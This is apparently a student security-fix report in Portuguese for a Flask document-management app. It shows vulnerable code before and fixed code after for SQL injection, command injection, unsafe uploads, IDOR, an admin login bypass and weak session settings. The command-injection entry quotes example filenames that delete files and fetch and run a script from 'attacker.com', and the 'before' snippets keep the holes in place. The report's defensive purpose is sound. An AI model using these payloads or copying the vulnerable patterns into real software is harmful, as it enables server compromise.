# Stage 3 - Correções de Vulnerabilidades

---

## V-01 — SQL Injection

**Problema:**
A função `prepare_query` em `utils.py` aceitava SQL e parâmetros, mas em vez de usar parametrização real do psycopg2, fazia string formatting com `%`. Isto permitia a um atacante injetar SQL arbitrário nos campos de login e listagem de documentos.

```python
# Antes — utils.py
def prepare_query(sql, params):
    sql = _log_query(sql, params)
    return sql

def _log_query(sql, params):
    try:
        return sql % params  # string formatting — vulnerável
    except Exception:
        return sql
```

```python
# Antes — db.py
def get_user_by_username(cur, username):
    query = utils.prepare_query("SELECT id, username, password, is_disabled FROM users WHERE username='%s'", username)
    cur.execute(query)
    return cur.fetchone()
```

```python
# Antes — app.py
def get_documents_for_user(cur, owner_id):
    query = f"""
        SELECT id,title,filename,uploaded_at
        FROM documents
        WHERE owner_id=%s
        ORDER BY uploaded_at DESC
    """ % owner_id
    cur.execute(query)
    return cur.fetchall()
```

**Fix:**
Substituída a string formatting por parametrização real do psycopg2 — o SQL e os parâmetros são passados separadamente ao `cur.execute()`, e o driver trata do escaping.

```python
# Depois — db.py
def get_user_by_username(cur, username):
    cur.execute(
        "SELECT id, username, password, is_disabled FROM users WHERE username = %s",
        (username,)
    )
    return cur.fetchone()
```

```python
# Depois — app.py
def get_documents_for_user(cur, owner_id):
    cur.execute(
        """
        SELECT id, title, filename, uploaded_at
        FROM documents
        WHERE owner_id = %s
        ORDER BY uploaded_at DESC
        """,
        (owner_id,)
    )
    return cur.fetchall()
```

O `prepare_query` em `utils.py` foi mantido mas já não é usado — devolve `sql, params` sem fazer formatting. Pode ser removido numa limpeza futura.

**Ficheiros:** `db.py`, `app.py`, `utils.py`

---

## V-02 — OS Command Injection ✅
 
**Problema:**
A função `extract_metadata` em `app.py` construía um comando shell por concatenação de strings (via `utils.build`) e executava-o com `os.popen()`. O `filename` vinha do caminho do ficheiro guardado em disco, que por sua vez derivava do nome original enviado pelo utilizador. Um atacante poderia enviar um ficheiro com nome como `foo; rm -rf /` ou `$(curl attacker.com/shell.sh | sh)` e executar código arbitrário no servidor.
 
```python
# Antes — app.py
def extract_metadata(filename):
    cmd = utils.build("stat ", str(filename), " 2>&1")
    return utils.call(cmd)
 
# utils.py
def call(cmd):
    return os.popen(cmd).read()
 
def build(*args):
    return " ".join(args)
```
 
**Fix:**
Substituído `os.popen()` por `subprocess.run()` com uma **lista de argumentos** (`shell=False` por omissão). O nome do ficheiro é passado como argumento direto ao processo `stat`, nunca interpretado pelo shell — a injeção torna-se impossível independentemente do conteúdo do nome.
 
```python
# Depois — app.py
import subprocess
 
def extract_metadata(filename):
    try:
        result = subprocess.run(
            ["stat", str(filename)],
            capture_output=True,
            text=True,
            timeout=5,
        )
        return result.stdout + result.stderr
    except Exception:
        return ""
```
 
As funções `build` e `call` em `utils.py` ficam agora sem uso (podem ser removidas numa limpeza futura a par de `prepare_query`).
 
**Ficheiros:** `app.py`

---

## V-03 — Upload sem validação ✅
 
**Problema:**
Três falhas em simultâneo. O `sanitize_filename` era ineficaz (apenas removia espaços, null bytes e barras invertidas) e o seu resultado era ignorado — o ficheiro era guardado com `uploaded_file.filename`, o nome original do utilizador. Não havia allowlist de extensões nem verificação do conteúdo real do ficheiro.
 
```python
# Antes — app.py
filename = utils.sanitize_filename(uploaded_file.filename)  # resultado ignorado
destination = upload_folder / uploaded_file.filename         # nome original usado
uploaded_file.save(destination)
```
 
```python
# Antes — utils.py
def sanitize_filename(filename):
    filename = filename.strip()
    filename = filename.replace("\x00", "")
    filename = filename.replace("\\", "/")
    return filename
```
 
Isto permitia:
- **Path traversal** — nome `../../etc/passwd` para escrever fora da pasta de uploads
- **Upload de ficheiros executáveis** — `.py`, `.sh`, `.php`, etc. sem qualquer restrição
- **Spoofing de tipo** — renomear um script malicioso para `documento.pdf`
**Fix:**
Substituído `sanitize_filename` por uma implementação que usa `werkzeug.secure_filename` (remove path traversal e caracteres perigosos) e valida a extensão contra uma allowlist. Adicionada função `validate_magic_bytes` que verifica os primeiros bytes do ficheiro. Em `app.py`, o ficheiro passa a ser guardado com o nome sanitizado e a inserção na BD usa também esse nome.
 
```python
# Depois — utils.py
ALLOWED_EXTENSIONS = {".pdf", ".txt", ".doc", ".docx", ".png", ".jpg", ".jpeg"}
 
MAGIC_BYTES = {
    ".pdf":  [(0, b"%PDF")],
    ".png":  [(0, b"\x89PNG")],
    ".jpg":  [(0, b"\xff\xd8\xff")],
    ".jpeg": [(0, b"\xff\xd8\xff")],
    ".doc":  [(0, b"\xd0\xcf\x11\xe0")],
    ".docx": [(0, b"PK\x03\x04")],
    ".txt":  [],
}
 
def sanitize_filename(filename):
    filename = secure_filename(filename)
    if not filename:
        return None
    ext = os.path.splitext(filename)[1].lower()
    if ext not in ALLOWED_EXTENSIONS:
        return None
    return filename
 
def validate_magic_bytes(file_stream, extension):
    signatures = MAGIC_BYTES.get(extension.lower(), [])
    if not signatures:
        return True
    header = file_stream.read(16)
    file_stream.seek(0)
    for offset, magic in signatures:
        if header[offset:offset + len(magic)] == magic:
            return True
    return False
```
 
```python
# Depois — app.py
filename = utils.sanitize_filename(uploaded_file.filename)
if not filename:
    flask.flash("File type not allowed.", "error")
    return flask.redirect(flask.url_for("documents_page"))
 
ext = os.path.splitext(filename)[1].lower()
if not utils.validate_magic_bytes(uploaded_file.stream, ext):
    flask.flash("File content does not match its extension.", "error")
    return flask.redirect(flask.url_for("documents_page"))
 
destination = upload_folder / filename  # nome sanitizado
uploaded_file.save(destination)
```
 
**Ficheiros:** `utils.py`, `app.py`
 

---

## V-04 — IDOR `/documents/<id>` ✅

**Problema:**
A rota `GET /documents/<id>` não tinha `@login_required` nem verificação de ownership. Qualquer pessoa — incluindo utilizadores não autenticados — conseguia aceder ao detalhe de qualquer documento apenas sabendo (ou adivinhando por enumeração) o `id` inteiro.

```python
# Antes — app.py
@app.route("/documents/<int:document_id>")
def document_details(document_id):
    # sem autenticação, sem verificação de ownership
    cur.execute("SELECT ... FROM documents WHERE id = %s", (document_id,))
    row = cur.fetchone()
    if not row:
        return "Document not found", 404
    return flask.render_template("document_details.html", document=document)
```

**Fix:**
Adicionado `@login_required` para garantir que só utilizadores autenticados chegam à rota. Após obter o documento da base de dados, é verificado se o `user_id` da sessão corresponde ao `owner_id` do documento — caso não corresponda, a rota devolve 403. O enunciado define o admin como gestor de contas (enable/disable), sem qualquer acesso a documentos de outros utilizadores, pelo que não há exceção para admin.

```python
# Depois — app.py
@app.route("/documents/<int:document_id>")
@login_required
def document_details(document_id):
    cur.execute("SELECT id, owner_id, title, filename, metadata FROM documents WHERE id = %s", (document_id,))
    row = cur.fetchone()

    if not row:
        return "Document not found", 404

    # V-04 — verificar ownership: só o dono pode ver o documento
    current_user_id = flask.session.get("user_id")
    owner_id = row[1]

    if current_user_id != owner_id:
        flask.abort(403)

    document = {"id": row[0], "owner_id": row[1], "title": row[2], "filename": row[3], "metadata": row[4]}
    return flask.render_template("document_details.html", document=document)
```

**Ficheiros:** `app.py`

---

## V-05 — Autenticação insegura ✅

**Problema:**
Duas falhas em simultâneo. Primeiro, a lógica de autenticação tinha um bypass total para admin por precedência de operadores — qualquer pessoa que soubesse o username `admin` entrava sem password. Segundo, as passwords estavam guardadas em plaintext na base de dados.

```python
# Antes — app.py
is_admin = username == "admin"

if user and (user[2] == password and not user[3]) or is_admin:
    flask.session["user_id"] = user[0] if username != "admin" else 1
    flask.session["username"] = user[1] if username != "admin" else username
```

```sql
-- Antes — db/init.sql
INSERT INTO users (username, password, is_disabled) VALUES
('admin', 'L|fP1D%327mB', FALSE),
('alice', 'tth1mJj5?£58', FALSE),
('bob', 'De586:Iq6}?!', FALSE);
```

**Fix:**
Removido o bypass do admin e substituída a comparação de plaintext por `bcrypt.checkpw`. As passwords na base de dados foram substituídas por hashes bcrypt.

```python
# Depois — app.py
if user and not user[3] and bcrypt.checkpw(password.encode("utf-8"), user[2].encode("utf-8")):
    flask.session["user_id"] = user[0]
    flask.session["username"] = user[1]
```

```sql
-- Depois — db/init.sql
INSERT INTO users (username, password, is_disabled) VALUES
('admin', '$2b$12$6BnTJxmeFECG7AbuYWEjVumyRyxBYrtNgDOCElfcTaghwc9uhCSC6', FALSE),
('alice', '$2b$12$tQ1obAxwA4FGyi/4MWHMQe5a.AFdoQ9flqrrbg0sj2M5Ea8XEMzJe', FALSE),
('bob', '$2b$12$p60o3qELhyx9HTi4.wjq3ers2cUHGJWrVhRt5z3kE8mE9aNJBiozy', FALSE);
```

**Ficheiros:** `app.py`, `db/init.sql`

---

## V-06 — IDOR `/documents?user_id=X`

---

## V-07 — Sem RBAC ✅

**Problema:**
A sessão não continha nenhum campo `role`. Não existia decorator `admin_required`. As rotas de administração (`/admin/users`, `/admin/users/<id>/enable`, `/admin/users/<id>/disable`) não estavam implementadas. Qualquer utilizador autenticado poderia, em princípio, aceder a funcionalidades administrativas sem qualquer verificação de papel.

```python
# Antes — app.py: sem role na sessão
flask.session["user_id"] = user[0]
flask.session["username"] = user[1]
# role nunca era armazenado

# Sem decorator admin_required
# Rotas /admin/* não implementadas
```

```sql
-- Antes — init.sql: sem coluna role
CREATE TABLE users (
    id SERIAL PRIMARY KEY,
    username TEXT UNIQUE NOT NULL,
    password TEXT NOT NULL,
    is_disabled BOOLEAN DEFAULT FALSE
);
```

**Fix:**
Adicionada coluna `role` à tabela `users` com CHECK constraint (`'user'` ou `'admin'`). O utilizador `admin` tem `role = 'admin'`; os restantes têm `role = 'user'`. O login passa a guardar o `role` na sessão. Foi criado o decorator `admin_required` que verifica `session["role"] == "admin"` e devolve 403 caso contrário. As três rotas de administração foram implementadas e protegidas com `@admin_required`.

```sql
-- Depois — init.sql
CREATE TABLE users (
    id SERIAL PRIMARY KEY,
    username TEXT UNIQUE NOT NULL,
    password TEXT NOT NULL,
    is_disabled BOOLEAN DEFAULT FALSE,
    role TEXT NOT NULL DEFAULT 'user' CHECK (role IN ('user', 'admin'))
);

INSERT INTO users (username, password, is_disabled, role) VALUES
('admin', '...', FALSE, 'admin'),
('alice', '...', FALSE, 'user'),
('bob',   '...', FALSE, 'user');
```

```python
# Depois — app.py: role guardado na sessão
flask.session["user_id"] = user[0]
flask.session["username"] = user[1]
flask.session["role"] = user[4]

# Decorator admin_required
def admin_required(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        if "user_id" not in flask.session:
            flask.flash("Please log in first.", "error")
            return flask.redirect(flask.url_for("login"))
        if flask.session.get("role") != "admin":
            flask.abort(403)
        return fn(*args, **kwargs)
    return wrapper

# Rotas protegidas
@app.route("/admin/users")
@admin_required
def admin_users(): ...

@app.route("/admin/users/<int:user_id>/disable", methods=["POST"])
@admin_required
def admin_disable_user(user_id): ...

@app.route("/admin/users/<int:user_id>/enable", methods=["POST"])
@admin_required
def admin_enable_user(user_id): ...
```

**Ficheiros:** `db/init.sql`, `web/app/db.py`, `web/app/app.py`, `web/templates/users.html`

---

## V-08 — XSS refletido via `?uploaded=`

---

## V-09 — XSS armazenado via `data-title`

---

## V-10 — Sem CSRF

---

## V-11 — `.env` não está no `.gitignore`

---

## V-12 — `debug=True` em produção

---

## V-13 — Credenciais da BD hardcoded no Dockerfile

---

## V-14 — `SECRET_KEY` com fallback fraco ✅

**Problema:**
Se a variável de ambiente `SECRET_KEY` não estivesse definida, a app usava `"dev-secret"` como fallback. Esta chave é pública, curta e previsível. O Flask usa a `secret_key` para assinar os cookies de sessão — se um atacante a conhecer, consegue forjar um cookie com qualquer `user_id`, incluindo o do admin.

```python
# Antes — app.py
app.secret_key = os.getenv("SECRET_KEY", "dev-secret")
```

```
# Antes — .env
SECRET_KEY=dev-secret-key
```

**Fix:**
A app passa a recusar arrancar se a `SECRET_KEY` não estiver definida. O valor no `.env` foi substituído por uma chave gerada com `secrets.token_hex(32)`.

```python
# Depois — app.py
secret_key = os.getenv("SECRET_KEY")
if not secret_key:
    raise RuntimeError("SECRET_KEY não está definida")
app.secret_key = secret_key
```

```
# Depois — .env
SECRET_KEY=<chave gerada com secrets.token_hex(32)>
```

**Ficheiros:** `app.py`, `.env`

---

## V-15 — Sem rate limiting no login

---

## V-16 — Sem audit logging

---

## V-17 — Cookies sem flags de segurança ✅

**Problema:**
Os cookies de sessão eram emitidos sem flags de segurança. Sem `HttpOnly`, o cookie é acessível via JavaScript, tornando-o vulnerável a roubo por XSS. Sem `Secure`, o cookie pode ser transmitido em HTTP não cifrado. Sem `SameSite`, não há proteção básica contra CSRF.

```python
# Antes — app.py (ausência de configuração)
app.secret_key = secret_key
app.config["UPLOAD_FOLDER"] = UPLOAD_FOLDER
# Sem qualquer configuração de flags nos cookies
```

**Fix:**
Adicionadas as três flags de segurança na configuração da app, imediatamente após a definição da `secret_key`.

```python
# Depois — app.py
app.secret_key = secret_key

app.config["SESSION_COOKIE_SECURE"] = True
app.config["SESSION_COOKIE_HTTPONLY"] = True
app.config["SESSION_COOKIE_SAMESITE"] = "Lax"

app.config["UPLOAD_FOLDER"] = UPLOAD_FOLDER
```

**Ficheiros:** `app.py`

---

## V-18 — Sem security headers HTTP

---

## V-19 — PyYAML 5.1 vulnerável 

**Problema:**
A versão 5.1 do PyYAML tem CVEs conhecidos que permitem execução de código arbitrário (RCE) através de deserialização de YAML não segura.

```txt
# Antes — requirements.txt
PyYAML==5.1
```

**Fix:**
Atualizada a versão para 6.0.2.

```txt
# Depois — requirements.txt
PyYAML==6.0.2
```

**Ficheiros:** `requirements.txt`

**Referência** https://nvd.nist.gov/vuln/detail/cve-2020-14343

---

## V-20 — Volume mount expõe código fonte